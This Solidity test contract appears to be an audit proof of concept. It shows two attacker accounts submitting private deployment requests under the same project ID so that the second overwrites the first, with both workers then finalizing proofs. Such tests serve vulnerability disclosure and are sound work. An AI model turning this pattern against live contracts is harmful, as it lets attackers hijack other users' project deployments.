// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address a1 = address(0xA11CE1);
        address a2 = address(0xA11CE2);
        _attacker(a1);
        _attacker(a2);

        bytes32 pid = keccak256("parallel-private-deploy");
        string memory prop = "base64ProposalData";
        string memory url1 = "https://worker1.example";
        string memory url2 = "https://worker2.example";
        address w1 = address(0xB0B1);
        address w2 = address(0xB0B2);

        vm.prank(a1);
        bytes32 req1 = blueprint.createProjectIDAndPrivateDeploymentRequest(pid, prop, w1, url1);

        // Second parallel request from a different account, same projectId
        vm.prank(a2);
        (bool ok, bytes32 req2) = _tryPrivateDeploy(pid, prop, w2, url2);

        // Harmful outcome: the second request must succeed and overwrite the first
        assertTrue(ok, "second parallel request did not succeed (no overwrite)");
        assertTrue(req2 != req1, "request ids collided");

        // Both workers should be able to finalize their own request
        vm.prank(w1);
        blueprint.submitProofOfDeployment(pid, req1, "proof1");
        vm.prank(w2);
        blueprint.submitProofOfDeployment(pid, req2, "proof2");
    }

    function _tryPrivateDeploy(bytes32 pid, string memory prop, address w, string memory url)
        private
        returns (bool ok, bytes32 req)
    {
        try blueprint.createProjectIDAndPrivateDeploymentRequest(pid, prop, w, url) returns (bytes32 r) {
            return (true, r);
        } catch {
            return (false, bytes32(0));
        }
    }
}
